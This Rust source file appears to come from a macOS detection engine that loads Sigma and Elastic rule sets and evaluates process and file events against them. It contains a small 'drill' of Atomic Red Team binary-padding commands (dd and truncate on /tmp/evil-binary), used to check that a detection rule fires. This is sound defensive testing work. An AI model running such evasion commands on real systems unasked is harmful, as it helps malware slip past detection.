/// Elastic's detection rules for macOS, those that translate into Sigma exactly over this
/// level's log, and the rest named with why.
pub static ELASTIC: Source = Source {
    name: "elastic",
    publisher: "Elastic",
    set: "Elastic's detection rules",
    url: "https://github.com/elastic/detection-rules",
    commit: "ac02ecf0d4129ee9aacb4d547982ae06c8d5435a",
    commit_date: None,
    licence: "Elastic-2.0",
    licence_name: "Elastic License 2.0",
    folder: "rules/elastic",
    files: ELASTIC_SHIPPED,
    schema: &ECS,
    translation: Some(Translation {
        record: "elastic",
        // `falsepositives` only where the upstream rule names some.
        keys: &[
            "title",
            "id",
            "status",
            "description",
            "references",
            "author",
            "license",
            "date",
            "modified",
            "tags",
            "falsepositives",
            "logsource",
            "detection",
            "level",
            "elastic",
        ],
        record_keys: &[
            "rule_id",
            "severity",
            "risk_score",
            "query_sha256",
            "kinds",
            "in_part_missing_fields",
            "also_asks_events",
            "null_sensitive",
            "folded_fields",
        ],
    }),
    not_taken: Some(include_str!("../rules/elastic/not-taken.tsv")),
    states_levels: true,
};

/// Elastic's behaviour rules for macOS, those that translate into Sigma exactly over this
/// level's log, and the rest named with why. They state no level, so none of them raises a
/// finding by itself; their matches are counted and handed over. The actions every one of them
/// carries upstream, stopping a process, are recorded by the translation as ignored, and the
/// core takes none.
pub static ELASTIC_BEHAVIOUR: Source = Source {
    name: "elastic-behaviour",
    publisher: "Elastic",
    set: "Elastic's behaviour rules",
    url: "https://github.com/elastic/protections-artifacts",
    commit: "d9ef7f6763e0ce52015f7b8ec398fd4e31697000",
    commit_date: None,
    licence: "Elastic-2.0",
    licence_name: "Elastic License 2.0",
    folder: "rules/elastic-behaviour",
    files: ELASTIC_BEHAVIOUR_SHIPPED,
    schema: &ECS,
    // No `level`, and the record's `severity` and `risk_score` are null.
    translation: Some(Translation {
        record: "elastic",
        keys: &[
            "title",
            "id",
            "status",
            "description",
            "references",
            "license",
            "tags",
            "logsource",
            "detection",
            "elastic",
        ],
        record_keys: &[
            "rule_id",
            "version",
            "severity",
            "risk_score",
            "query_sha256",
            "kinds",
            "in_part_missing_fields",
            "also_asks_events",
            "null_sensitive",
            "folded_fields",
            "actions_ignored",
            "elastic_also_evaluates_on",
        ],
    }),
    not_taken: Some(include_str!("../rules/elastic-behaviour/not-taken.tsv")),
    states_levels: false,
};

/// Immunity Core's own rules: each file's path under `rules/immunity` and its text. A rule is written
/// here only where no published rule exists, so the list may be empty; each file has two
/// samples beside it, an event it must match and one it must not, which a test holds it to
/// (`docs/rules.md`). A test holds this list to the folder.
pub const IMMUNITY_SHIPPED: &[(&str, &str)] = shipped![
    "rules/immunity";
    "launch_item_registered.yml",
    "ssh_sign_in_accepted.yml",
    "ssh_sign_in_refused.yml",
];

/// Immunity Core's own rules over the event log, in Sigma, read as SigmaHQ's are and under its
/// taxonomy. They live in this repository and arrive with a new version of the program: no
/// commit of another repository is recorded, and nothing updates them from outside.
pub static IMMUNITY: Source = Source {
    name: "immunity",
    publisher: "Immunity Core",
    set: "Immunity Core's own rules",
    url: "https://github.com/nuanu-ai/immunity-core",
    commit: "",
    commit_date: None,
    licence: "MIT",
    licence_name: "MIT License",
    folder: "rules/immunity",
    files: IMMUNITY_SHIPPED,
    schema: &SIGMA_TAXONOMY,
    translation: None,
    not_taken: None,
    states_levels: true,
};

/// Every set shipped, in the order their rules are listed and asked.
pub static SOURCES: [&Source; 4] = [&SIGMAHQ, &ELASTIC, &ELASTIC_BEHAVIOUR, &IMMUNITY];

/// Where each field of a schema stands among the values of an event: a program start's
/// fields first, then a file event's and a connection's, each followed by its folded companions where the schema
/// has them, so that one search over the values serves every kind.
struct Layout {
    schema: &'static Schema,
    names: Vec<String>,
    /// Which of `names` are numbers.
    numbers: Vec<bool>,
    /// Which of `names` are booleans.
    booleans: Vec<bool>,
    /// Where the fields of each kind begin (`Kind::index`), and the end of the last.
    at: [usize; 4],
    /// For each field in `names`, the index of its base field when it is a folded companion, or
    /// `None` when it is a base field.
    folded_of: Vec<Option<usize>>,
    /// Which of the fields that may be not known each field is, a folded copy as its field
    /// (`unknown::group`).
    parent: Vec<Unknown>,
    /// Which texts the rules of this schema need in each field, numbered.
    wanted: Wanted,
    /// Those texts searched for once per event; `None` asks every rule. Built at the first
    /// event, so that an answer that evaluates nothing never builds them.
    texts: std::sync::OnceLock<Option<Texts>>,
    /// Evaluated rules and steps of this layout, partitioned by `Kind::index`,
    /// stored by their place in `Rules::rules` then `Rules::steps`, in ascending order.
    by_kind: [Vec<usize>; 3],
    /// Where the steps (`i >= rules.len()`) start in each `by_kind[k]`.
    steps_at: [usize; 3],
}

/// Lazily extracted base fields of one event form in a `Layout`.
struct Form<'a> {
    subject: Subject<'a>,
    file_name: &'a str,
    base: Vec<Option<Option<String>>>,
}

impl Form<'_> {
    fn get(&mut self, layout: &Layout, base_idx: usize) -> Option<&str> {
        let kind = self.subject.kind();
        let offset = base_idx - layout.range(kind).start;
        self.base[offset]
            .get_or_insert_with(|| match self.subject {
                Subject::Start(s) => (layout.schema.process[offset].1)(s),
                Subject::File(f) => (layout.schema.acted(kind)[offset].1)(f, self.file_name),
            })
            .as_deref()
    }
}

impl Layout {
    fn new(schema: &'static Schema) -> Layout {
        let mut names = Vec::new();
        let mut numbers = Vec::new();
        let mut booleans = Vec::new();
        let mut folded_of = Vec::new();
        let mut kind = |base: Vec<&str>| {
            let start = names.len();
            let mut texts = Vec::new();
            for (j, n) in base.iter().enumerate() {
                let is_num = schema.numbers.contains(n);
                let is_bool = schema.booleans.contains(n);
                names.push((*n).to_string());
                numbers.push(is_num);
                booleans.push(is_bool);
                folded_of.push(None);
                if !is_num && !is_bool {
                    texts.push((start + j, *n));
                }
            }
            if let Some(p) = schema.folded {
                for (base_idx, n) in texts {
                    names.push(format!("{p}{n}"));
                    numbers.push(false);
                    booleans.push(false);
                    folded_of.push(Some(base_idx));
                }
            }
            names.len()
        };
        let file_at = kind(schema.process.iter().map(|(n, _)| *n).collect());
        let connection_at = kind(schema.file.iter().map(|(n, _)| *n).collect());
        let end = kind(schema.connection.iter().map(|(n, _)| *n).collect());
        let at = [0, file_at, connection_at, end];
        assert!(
            at.windows(2).all(|w| w[1] - w[0] <= 64),
            "event exceeds 64-field bitmask"
        );
        let parent = Kind::ALL
            .into_iter()
            .flat_map(|k| {
                names[at[k.index()]..at[k.index() + 1]]
                    .iter()
                    .map(move |n| (k, n))
            })
            .map(|(k, n)| unknown::group(schema, k, n))
            .collect();
        Layout {
            schema,
            names,
            numbers,
            booleans,
            at,
            folded_of,
            parent,
            wanted: Wanted::new(),
            texts: std::sync::OnceLock::new(),
            by_kind: Default::default(),
            steps_at: [0; 3],
        }
    }

    fn texts(&self) -> Option<&Texts> {
        self.texts
            .get_or_init(|| Texts::new(&self.wanted, self.at))
            .as_ref()
    }

    fn candidates(&self, kind: Kind, steps_only: bool) -> &[usize] {
        let k = kind.index();
        if steps_only {
            &self.by_kind[k][self.steps_at[k]..]
        } else {
            &self.by_kind[k]
        }
    }

    fn eval_start<'a>(&self, start: &'a ProcessStart) -> Form<'a> {
        Form {
            subject: Subject::Start(start),
            file_name: "",
            base: vec![None; self.schema.process.len()],
        }
    }

    fn eval_forms<'a>(&self, subject: Subject<'a>) -> Vec<Form<'a>> {
        match subject {
            Subject::Start(s) => vec![self.eval_start(s)],
            Subject::File(f) => {
                let names = if self.schema.links {
                    f.names()
                } else {
                    vec![f.path.as_str()]
                };
                names
                    .into_iter()
                    .map(|file_name| Form {
                        subject,
                        file_name,
                        base: vec![None; self.schema.acted(subject.kind()).len()],
                    })
                    .collect()
            }
        }
    }

    /// The evaluator's event for one form, inserting only the fields of `kind` present in
    /// `needed`: base fields are extracted lazily and folded companions are folded on demand.
    fn event_for(&self, kind: Kind, form: &mut Form, needed: u64) -> sigma_rust::Event {
        let mut event = sigma_rust::Event::new();
        for (bit, i) in self.range(kind).enumerate() {
            if needed & (1u64 << bit) == 0 {
                continue;
            }
            let base_idx = self.folded_of[i].unwrap_or(i);
            let Some(value) = form.get(self, base_idx) else {
                continue;
            };
            let name = self.names[i].as_str();
            if self.folded_of[i].is_some() {
                event.insert(name, fold(value));
            } else if self.numbers[i]
                && let Ok(n) = value.parse::<i64>()
            {
                event.insert(name, n);
            } else if self.booleans[i]
                && let Ok(b) = value.parse::<bool>()
            {
                event.insert(name, b);
            } else {
                event.insert(name, value.to_string());
            }
        }
        event
    }

    /// Where the fields of `kind` stand among the values.
    fn range(&self, kind: Kind) -> std::ops::Range<usize> {
        self.at[kind.index()]..self.at[kind.index() + 1]
    }

    /// The names of what an event of `kind` gives under this schema.
    fn names(&self, kind: Kind) -> &[String] {
        &self.names[self.range(kind)]
    }

    /// A field of `kind` by its name, as its place among the values.
    fn field(&self, kind: Kind, name: &str) -> Option<usize> {
        let range = self.range(kind);
        let at = range.start;
        self.names[range]
            .iter()
            .position(|n| n == name)
            .map(|i| at + i)
    }

    /// The values of every field, `names` long, the other kind's absent. A file event gives one
    /// set of values for each name its file has where the schema says so: a rule matches the
    /// event when it matches any of them.
    #[cfg(test)]
    fn forms(&self, subject: Subject) -> Vec<Vec<Option<String>>> {
        let schema = self.schema;
        let texts: Vec<bool> = (self.numbers.iter().zip(&self.booleans))
            .map(|(n, b)| !n && !b)
            .collect();
        let with_folded = |base: Vec<Option<String>>, texts: &[bool]| -> Vec<Option<String>> {
            let mut values = base.clone();
            if schema.folded.is_some() {
                values.extend(
                    base.iter()
                        .zip(texts)
                        .filter(|(_, text)| **text)
                        .map(|(v, _)| v.as_deref().map(fold)),
                );
            }
            values
        };
        let process_numbers = &texts[..schema.process.len()];
        match subject {
            Subject::Start(s) => {
                let base = schema.process.iter().map(|(_, take)| take(s)).collect();
                let mut values = with_folded(base, process_numbers);
                values.resize(self.names.len(), None);
                vec![values]
            }
            Subject::File(f) => {
                let acted = schema.acted(subject.kind());
                let range = self.range(subject.kind());
                let names = if schema.links {
                    f.names()
                } else {
                    vec![f.path.as_str()]
                };
                names
                    .into_iter()
                    .map(|name| {
                        let mut values = vec![None; range.start];
                        let base = acted.iter().map(|(_, take)| take(f, name)).collect();
                        values.extend(with_folded(base, &texts[range.start..][..acted.len()]));
                        values.resize(self.names.len(), None);
                        values
                    })
                    .collect()
            }
        }
    }

    /// The evaluator's event for one set of values of a kind: a field the event does not give
    /// stays absent, and an absent field matches nothing. A number is given as one.
    #[cfg(test)]
    fn event(&self, kind: Kind, values: &[Option<String>]) -> sigma_rust::Event {
        let mut event = sigma_rust::Event::new();
        for i in self.range(kind) {
            let Some(value) = &values[i] else { continue };
            let name = self.names[i].as_str();
            if self.numbers[i]
                && let Ok(n) = value.parse::<i64>()
            {
                event.insert(name, n);
            } else if self.booleans[i]
                && let Ok(b) = value.parse::<bool>()
            {
                event.insert(name, b);
            } else {
                event.insert(name, value.clone());
            }
        }
        event
    }
}

/// An event the rules are asked about.
#[derive(Clone, Copy, Debug)]
pub enum Subject<'a> {
    Start(&'a ProcessStart),
    File(&'a FileEvent),
}

impl<'a> From<&'a ProcessStart> for Subject<'a> {
    fn from(s: &'a ProcessStart) -> Self {
        Subject::Start(s)
    }
}

impl<'a> From<&'a FileEvent> for Subject<'a> {
    fn from(f: &'a FileEvent) -> Self {
        Subject::File(f)
    }
}

impl Subject<'_> {
    pub fn kind(&self) -> Kind {
        match self {
            Subject::Start(_) => Kind::Process,
            Subject::File(f) if f.connection.is_some() => Kind::Connection,
            Subject::File(_) => Kind::File,
        }
    }

    /// What it does not know: of a program start, its parent, effective parent and signer; of a
    /// file event, the signer of the process that acted.
    fn unknown(&self) -> Sides {
        match self {
            Subject::Start(s) => unknown::of(s),
            Subject::File(f) => unknown::of_file(f),
        }
    }

    /// Which of `crate::events::KEEPS` the collector that wrote its line kept.
    fn kept(&self) -> crate::events::Keeps {
        match self {
            Subject::Start(s) => s.kept,
            Subject::File(f) => f.kept,
        }
    }

    /// Which bit of `crate::events::FILE_KINDS` a file event is; 0 for a program start.
    fn file_kind(&self) -> crate::events::FileKinds {
        match self {
            Subject::Start(_) => 0,
            Subject::File(f) => crate::events::file_kind_bit(f.action),
        }
    }
}

/// The drill: Atomic Red Team's tests ffe2346c-abd5-4b45-a713-bf5f1ebd573a and
/// e22a9e89-69c7-410f-a473-e6c212cd2292 (T1027.001), as the program starts their commands
/// make. `sh` runs each line; the redirection to the padded file is the shell's, so the
/// program gets only these arguments. Each must raise "Binary Padding - MacOS". The summary
/// runs them through this binary's evaluator, so it says whether the evaluator works here.
pub const DRILL_RULE: &str = "95361ce5-c891-4b0a-87ca-e24607884a96";
pub const DRILL: [(&str, &str, &[&str]); 4] = [
    (
        "ffe2346c-abd5-4b45-a713-bf5f1ebd573a",
        "/bin/dd",
        &["dd", "if=/dev/zero", "bs=1", "count=1"],
    ),
    (
        "ffe2346c-abd5-4b45-a713-bf5f1ebd573a",
        "/bin/dd",
        &["dd", "if=/dev/random", "bs=1", "count=1"],
    ),
    (
        "ffe2346c-abd5-4b45-a713-bf5f1ebd573a",
        "/bin/dd",
        &["dd", "if=/dev/urandom", "bs=1", "count=1"],
    ),
    (
        "e22a9e89-69c7-410f-a473-e6c212cd2292",
        "/usr/bin/truncate",
        &["truncate", "-s", "+1", "/tmp/evil-binary"],
    ),
];

/// A drill start: started by `sh`, as Atomic Red Team's `sh` executor starts it.
pub fn drill_start(image: &str, args: &[&str]) -> ProcessStart {
    ProcessStart {
        executable: image.to_string(),
        args: args.iter().map(|a| a.to_string()).collect(),
        parent_executable: Some("/bin/sh".to_string()),
        ..ProcessStart::default()
    }
}

/// How bad, Sigma's levels; their names are OCSF's severity names. Elastic's severities, `low`,
/// `medium`, `high` and `critical`, are levels of the same names.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    Informational,
    Low,
    Medium,
    High,
    Critical,
}

const LEVELS: [(&str, Level); 5] = [
    ("informational", Level::Informational),
    ("low", Level::Low),
    ("medium", Level::Medium),
    ("high", Level::High),
    ("critical", Level::Critical),
];

impl Level {
    /// Whether a match of a rule of this level raises a finding. Sigma's specification says a
    /// `high` rule "should trigger an internal alert" and that lower levels are rarely an
    /// incident; every lower match is counted only.
    pub fn raises(self) -> bool {
        self >= Level::High
    }

    pub fn as_str(self) -> &'static str {
        LEVELS
            .iter()
            .find(|(_, l)| *l == self)
            .map_or("", |(n, _)| n)
    }
}

/// The words for a rule whose set states no level.
pub const NO_LEVEL: &str = "no level stated";

/// The heading of the rules whose set states no level, wherever rules are ordered or cut by
/// severity. No level is not a place on that scale: those rules are a group of their own, after
/// the rules with a level, and never ranked among them.
pub const NO_LEVEL_GROUP: &str = "of a set that states no level";

/// How mature a rule is, Sigma's statuses.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Status {
    Stable,
    Test,
    Experimental,
    Deprecated,
    Unsupported,
}

const STATUSES: [(&str, Status); 5] = [
    ("stable", Status::Stable),
    ("test", Status::Test),
    ("experimental", Status::Experimental),
    ("deprecated", Status::Deprecated),
    ("unsupported", Status::Unsupported),
];

impl Status {
    /// How sure a finding from a rule of this status is, as OCSF's confidence names it. A
    /// published rule is written from attacks seen elsewhere and was never tuned to this Mac,
    /// where coding agents and build tools start `grep`, `curl`, `osascript` and `dd` all day,
    /// so no status makes a match sure. SigmaHQ calls a rule `stable` once it has been used in
    /// several environments for some time with its false positives listed: medium. `test`,
    /// which is 67 of the 69 macOS rules, says false positives may still be found, and
    /// `experimental` that it is new: low. No published false-positive rate for these rules
    /// on developer Macs was found. So a finding from a
    /// shipped `test` rule is never urgent: it is shown, and the app does not alert on it.
    pub fn confidence(self) -> &'static str {
        match self {
            Status::Stable => "medium",
            Status::Test | Status::Experimental | Status::Deprecated | Status::Unsupported => "low",
        }
    }

    pub fn as_str(self) -> &'static str {
        STATUSES
            .iter()
            .find(|(_, s)| *s == self)
            .map_or("", |(n, _)| n)
    }
}

/// What a rule says about itself. Text from the rule, returned as data.
#[derive(Debug)]
pub struct Meta {
    pub id: String,
    /// Its name: its set and its id, `sigma:<id>`, `elastic:<id>` or `elastic-behaviour:<id>`,
    /// the same in every command. A finding of a rule of a set that raises carries it.
    pub name: String,
    pub title: String,
    /// `None` for a rule of a set that states no level (`Source::states_levels`). That is not a
    /// place on the scale of severity: wherever rules are ordered or cut by level, the rules
    /// with none are a group of their own (`NO_LEVEL_GROUP`).
    pub level: Option<Level>,
    pub status: Status,
    /// The rule's `author` field. The Detection Rule License asks that a message made from a
    /// match keeps it.
    pub author: Option<String>,
    /// ATT&CK technique ids from its `attack.t…` tags, as `T1027.001`.
    pub techniques: Vec<String>,
    /// The rule's `description`: what it looks for, in its author's words.
    pub description: Option<String>,
    /// The rule's `falsepositives`: what its authors say can match without harm, each item's white
    /// space one space. Empty for a rule that names none. It describes; nothing is judged by it.
    pub false_positives: Vec<String>,
    /// The set it comes from.
    pub source: &'static Source,
    /// For a sequence rule, how many events each of its matches holds, its steps (`sequences`);
    /// 0 for a rule over one event.
    pub steps: usize,
}

impl Meta {
    /// Whether a match of this rule raises a finding, a sequence rule's completion as a rule over
    /// one event's match: only a rule that states a level that raises (`Level::raises`). A rule
    /// with no level is counted and handed over, like one below high.
    pub fn raises(&self) -> bool {
        self.level.is_some_and(Level::raises)
    }

    /// Its level's name for a machine, `None` when it states none.
    pub fn level_name(&self) -> Option<&'static str> {
        self.level.map(Level::as_str)
    }
}

/// A rule's level as the contract gives it: `not_stated` for a rule whose set states none.
/// A reader built before that value was added reads it as one it does not know, so as the
/// highest level; whether the match raised a finding is `raised`'s to say, never the level's.
pub(crate) fn level(m: &Meta) -> i32 {
    m.level_name().map_or(
        crate::contract::v1::Level::NotStated as i32,
        crate::contract::value_of::<crate::contract::v1::Level>,
    )
}

pub fn rule(file: &str, m: &Meta) -> crate::contract::v1::Rule {
    use crate::escaped::whole;
    crate::contract::v1::Rule {
        name: m.name.clone(),
        file: file.to_string(),
        id_text: whole(&m.id),
        title_text: whole(&m.title),
        level: level(m),
        techniques_text: m.techniques.iter().map(|t| whole(t)).collect(),
        author_text: m.author.as_deref().map(whole),
        source: m.source.name.to_string(),
        set: m.source.set.to_string(),
        steps: m.steps as u32,
    }
}

/// What this level does with a rule. Whether a rule it can evaluate watches this Mac now is
/// another question, the level's state and what its collector records:
/// `crate::status::rules_section`.
#[derive(Debug, PartialEq)]
pub enum Placement {
    /// Every part of the rule can match an event of its kind.
    Evaluated,
    /// Evaluated, but these alternatives never match here, for a field this level does not
    /// have or a part the translation could not carry; the rest of the rule can.
    InPart(Vec<Branch>),
    NotEvaluated(Reason),
}

/// One alternative of a rule that never matches at this level.
#[derive(Debug, PartialEq)]
pub struct Branch {
    /// The selection it is an alternative of; `None` for an alternative of the upstream rule
    /// that the translation left out.
    pub selection: Option<String>,
    /// The fields it needs that an event of its kind does not give.
    pub fields: Vec<String>,
    /// For an alternative the translation left out, what the translation recorded of it, as it
    /// wrote it: `needs_fields <field>`, or `backslash_in_wildcard <field>: <pattern>`.
    pub said: Option<String>,
}

/// Why a rule is not evaluated. The codes are a closed vocabulary; the last four are the
/// translation's reasons for an upstream rule it did not take.
#[derive(Clone, Debug, PartialEq)]
pub enum Reason {
    /// It is about another kind of event, named by its logsource category, or for an upstream
    /// rule not taken by the kind and actions the translation read, which this level does not
    /// read.
    NeedsEvents(String),
    /// A selection it cannot do without needs fields an event of its kind does not give.
    NeedsFields(Vec<String>),
    /// It searches the whole message for keywords, and this level has fields, not messages.
    KeywordSearch,
    /// It could not be read, with what the parser said.
    NotParsed(String),
    /// It correlates several events in a sequence, which a Sigma rule over one event cannot.
    Sequence,
    /// It is written in a query language, or is a rule of a type, that is not translated.
    NotEql,
    /// It holds a backslash in a wildcard pattern, whose meaning in Elasticsearch is not
    /// documented, in a part it cannot do without.
    BackslashInWildcard,
    /// It is about program starts and file events at once.
    SpansKinds,
    /// It could never be true over the events here, such as one that asks for a field no event
    /// of its kind has.
    NeverTrue,
    /// A part it cannot do without is a regular expression of EQL's, which is not translated.
    Regex,
    /// A part it cannot do without uses a construct of EQL's that the translation does not
    /// carry: a function, a comparison with a value of another type, `descendant of`.
    Unsupported,
    /// A part it cannot do without compares one field of the event with another, which a Sigma
    /// rule cannot.
    Function,
}

impl Reason {
    pub fn code(&self) -> &'static str {
        match self {
            Reason::NeedsEvents(_) => "needs_events",
            Reason::NeedsFields(_) => "needs_fields",
            Reason::KeywordSearch => "keyword_search",
            Reason::NotParsed(_) => "not_parsed",
            Reason::Sequence => "sequence",
            Reason::NotEql => "not_eql",
            Reason::BackslashInWildcard => "backslash_in_wildcard",
            Reason::SpansKinds => "spans_kinds",
            Reason::NeverTrue => "never_true",
            Reason::Regex => "regex",
            Reason::Unsupported => "unsupported",
            Reason::Function => "function",
        }
    }
}

/// A rule's compiled evaluator: compiled upfront when loading ad-hoc test rules, or on first
/// evaluation for shipped rules so commands that only read metadata compile no expressions.
enum Compiled {
    None,
    Eager(sigma_rust::Rule),
    Lazy {
        yaml: &'static str,
        rule: std::sync::OnceLock<Option<sigma_rust::Rule>>,
    },
}

impl Compiled {
    fn as_ref(&self) -> Option<&sigma_rust::Rule> {
        match self {
            Compiled::None => None,
            Compiled::Eager(r) => Some(r),
            Compiled::Lazy { yaml, rule } => rule
                .get_or_init(|| serde_norway::from_str(yaml).ok())
                .as_ref(),
        }
    }

    #[cfg(test)]
    fn is_compiled(&self) -> bool {
        match self {
            Compiled::None => false,
            Compiled::Eager(_) => true,
            Compiled::Lazy { rule, .. } => rule.get().is_some(),
        }
    }
}

/// One shipped rule, read once, or one upstream rule its set names as not taken.
pub struct Loaded {
    /// Its path under its source's folder; for an upstream rule not taken, the upstream file's
    /// path under its `rules/` folder.
    pub file: &'static str,
    /// The set it comes from.
    pub source: &'static Source,
    /// `None` when it could not be parsed, and for a step of a sequence rule, which is never
    /// listed by itself.
    pub meta: Option<Meta>,
    pub placement: Placement,
    /// The kind of event it is about; `None` for a kind this level does not read, a rule that
    /// could not be read, or an upstream rule not taken.
    pub kind: Option<Kind>,
    /// For a rule or step about file events (`Kind::File`), which kinds in `events::FILE_KINDS`
    /// it reads (from the translation record's `kinds`, or `create` and `rename` for SigmaHQ's
    /// `file_event` rules). For a sequence rule, the union of its steps' kinds. `CONNECTION`
    /// for a rule about connections, and 0 for any other.
    pub file_kinds: crate::events::FileKinds,
    /// For an upstream rule not taken, what the translation said of it, as it said it.
    pub detail: Option<&'static str>,
    rule: Compiled,
    /// Which of `Rules::layouts` its events are given in: its source's schema.
    layout: usize,
    /// What an event must hold for the rule to be able to match it.
    need: Need,
    /// Bitmask of field indices within the event kind named in the rule's detection.
    fields: u64,
    /// What of `crate::events::KEEPS` the fields it reads need its collector to have kept, and
    /// those fields: it is not asked about a line whose collector did not keep them.
    pub needs: crate::events::Keeps,
    pub needs_fields: Vec<String>,
    /// What it reads of a program start's parent, and what it answers where that is not known.
    open: unknown::Open,
    /// For a sequence rule, its steps and keys: it is never asked about an event itself, its
    /// steps are (`Rules::steps`).
    pub(crate) sequence: Option<Box<crate::sequences::Sequence>>,
}

impl Loaded {
    /// An upstream rule its set names as not taken: no file of it is shipped.
    pub fn not_taken(&self) -> bool {
        self.detail.is_some()
    }

    /// A rule read whole of a set that states no level: one of `NO_LEVEL_GROUP`.
    pub fn states_no_level(&self) -> bool {
        self.meta.as_ref().is_some_and(|m| m.level.is_none())
    }

    /// Evaluated, wholly or in part, over events of this kind.
    #[cfg(test)]
    fn asked_of(&self, kind: Kind) -> bool {
        self.kind == Some(kind) && !matches!(self.placement, Placement::NotEvaluated(_))
    }

    /// Evaluated, wholly or in part, and reads a field the collector does not keep when it does
    /// not keep `missing`: it judges nothing while that collector writes the log.
    pub fn silenced_by(&self, missing: crate::events::Keeps) -> bool {
        self.needs & missing != 0 && !matches!(self.placement, Placement::NotEvaluated(_))
    }

    /// Asked about `subject`. A sequence rule never is: its steps are.
    #[cfg(test)]
    fn asked_about(&self, subject: Subject) -> bool {
        let kind = subject.kind();
        self.asked_of(kind)
            && (kind != Kind::File || self.file_kinds & subject.file_kind() != 0)
            && self.needs & !subject.kept() == 0
            && self.sequence.is_none()
    }

    /// The kinds of event it is about: a sequence rule's, those of its steps.
    pub fn kinds(&self, rules: &Rules) -> Vec<Kind> {
        match &self.sequence {
            Some(seq) => {
                let mut kinds = Vec::new();
                for kind in seq.steps.iter().filter_map(|d| rules.steps[*d].kind) {
                    if !kinds.contains(&kind) {
                        kinds.push(kind);
                    }
                }
                kinds
            }
            None => self.kind.into_iter().collect(),
        }
    }

    /// What fields of a program start's parent and effective parent the rule reads (`unknown`).
    pub fn reads(&self) -> unknown::Unknown {
        self.open.reads
    }

    /// Reads the arguments of a program start's parent: where the log does not give them, a start
    /// its other conditions do not settle is not judged.
    pub fn reads_parent_args(&self) -> bool {
        self.open.reads & unknown::ARGS != 0
    }

    /// The parent's arguments and signer come from the same line.
    fn reads_parent_line(&self) -> bool {
        self.open.reads & (unknown::ARGS | unknown::PARENT_SIGNER) != 0
    }

    /// Reads Elastic's effective parent (`process.Ext.effective_parent.executable` or `.name`),
    /// stood in for by macOS's responsible process.
    pub fn reads_effective_parent(&self) -> bool {
        self.open.reads & unknown::EFFECTIVE_PARENT != 0
    }

    /// What it answers of `event`, which does not know `unknown` of its parent and effective
    /// parent.
    fn answer(&self, event: &mut sigma_rust::Event, unknown: Sides) -> Answer {
        match self.rule.as_ref() {
            Some(r) => self.open.answer(r, event, unknown, self.source.schema),
            None => Answer::No,
        }
    }
}

/// What the rules answer of one event: the rules it matched, and those it could not be judged by,
/// each in the order they are shipped (`unknown`); and what each step of a sequence rule answered,
/// by its place among `Rules::steps`, which is never a match of a rule by itself.
pub struct Judgement<'a> {
    pub matched: Vec<Match<'a>>,
    pub not_judged: Vec<Match<'a>>,
    pub steps: Vec<Answer>,
}

/// A rule an event matched.
pub struct Match<'a> {
    pub file: &'static str,
    pub meta: &'a Meta,
}

pub struct Rules {
    pub rules: Vec<Loaded>,
    /// The steps of the sequence rules, each a rule over one event that is asked like any other,
    /// never listed, counted or recorded by itself (`crate::sequences`).
    pub steps: Vec<Loaded>,
    /// One for each schema the rules use, in the order first used.
    layouts: Vec<Layout>,
    /// Whether any rule or step reads the arguments or signer of a program start's parent.
    has_parent_line: bool,
    /// The sequence rules, by their place among `rules`.
    sequences: Vec<usize>,
    /// The longest `maxspan` of the sequence rules plus τ, in milliseconds; `None` without one.
    window: Option<i64>,
    /// The shortest `maxspan` of the sequence rules plus τ, in milliseconds; `None` without one.
    shortest_window: Option<i64>,
}

static SHIPPED_RULES: std::sync::OnceLock<Rules> = std::sync::OnceLock::new();

/// How many events each rule matched, by its id: in the last day, and in the last week.
pub type MatchedByRule<'a> = (&'a BTreeMap<String, i64>, &'a BTreeMap<String, i64>);

impl Rules {
    /// Whether an event of this kind is asked of any rule or step, or, `steps_only`, of any step.
    pub(crate) fn asks(&self, kind: Kind, steps_only: bool) -> bool {
        (self.layouts.iter()).any(|l| !l.candidates(kind, steps_only).is_empty())
    }

    /// Every shipped rule of every set, loaded once per process. `Rules::of` reads metadata,
    /// placement and prefilter needs from YAML upfront and compiles each rule's evaluator
    /// (`sigma_rust::Rule`, with its regular expressions) on first evaluation after its
    /// prefilter matches.
    pub fn shipped() -> &'static Rules {
        SHIPPED_RULES.get_or_init(|| Rules::of(&SOURCES))
    }

    /// Every rule of these sets: their files, then the upstream rules they did not take.
    pub fn of(sources: &[&'static Source]) -> Rules {
        let mut loading = Loading {
            lazy: true,
            ..Default::default()
        };
        for source in sources {
            for (file, text) in source.files {
                loading.add(source, file, text);
            }
            for line in source.not_taken.into_iter().flat_map(|t| t.lines().skip(1)) {
                loading.not_taken(source, line);
            }
        }
        loading.done()
    }

    /// Every shipped rule, and these files as rules of `source`'s set after them.
    #[cfg(test)]
    pub fn shipped_and(source: &'static Source, files: &[(&'static str, &'static str)]) -> Rules {
        let mut loading = Loading {
            lazy: true,
            ..Default::default()
        };
        for set in SOURCES {
            for (file, text) in set.files {
                loading.add(set, file, text);
            }
        }
        loading.lazy = false;
        for (file, text) in files {
            loading.add(source, file, text);
        }
        loading.done()
    }

    /// These files, as rules of SigmaHQ's set.
    #[cfg(test)]
    pub fn load(files: &[(&'static str, &'static str)]) -> Rules {
        Rules::load_as(&SIGMAHQ, files)
    }

    /// These files, as rules of `source`'s set.
    #[cfg(test)]
    pub fn load_as(source: &'static Source, files: &[(&'static str, &'static str)]) -> Rules {
        let mut loading = Loading::default();
        for (file, text) in files {
            loading.add(source, file, text);
        }
        loading.done()
    }

    /// A rule by its id, among those that could be read.
    pub fn by_id(&self, id: &str) -> Option<&Loaded> {
        self.rules
            .iter()
            .find(|l| l.meta.as_ref().is_some_and(|m| m.id == id))
    }

    /// A rule by its name, its set and its id.
    pub fn by_name(&self, rule: &str) -> Option<&Loaded> {
        self.rules
            .iter()
            .find(|l| l.meta.as_ref().is_some_and(|m| m.name == rule))
    }

    /// The rules this event matches, in the order they are shipped (`judge`).
    pub fn evaluate<'e>(&self, subject: impl Into<Subject<'e>>) -> Vec<Match<'_>> {
        self.judge(subject).matched
    }

    /// What the rules answer of this event, each in the order they are shipped. Only rules of its
    /// kind that are evaluated, wholly or in part, are asked, each about the event as its source's
    /// schema gives it, and of them only those whose `Need` the event holds, every text of a field
    /// not known counted as held: a rule whose need it does not hold cannot match it, so the answer
    /// is the one `judge_each` gives by asking every rule of its kind. A rule that reads nothing
    /// the event does not know is asked once; one that does is asked by its bounds (`unknown`).
    pub fn judge<'e>(&self, subject: impl Into<Subject<'e>>) -> Judgement<'_> {
        self.judged_from(subject.into(), false)
    }

    /// What the steps of the sequence rules answer of this event, the rules not asked: what a
    /// reader that builds the sequences' state at a place asks of the lines before it.
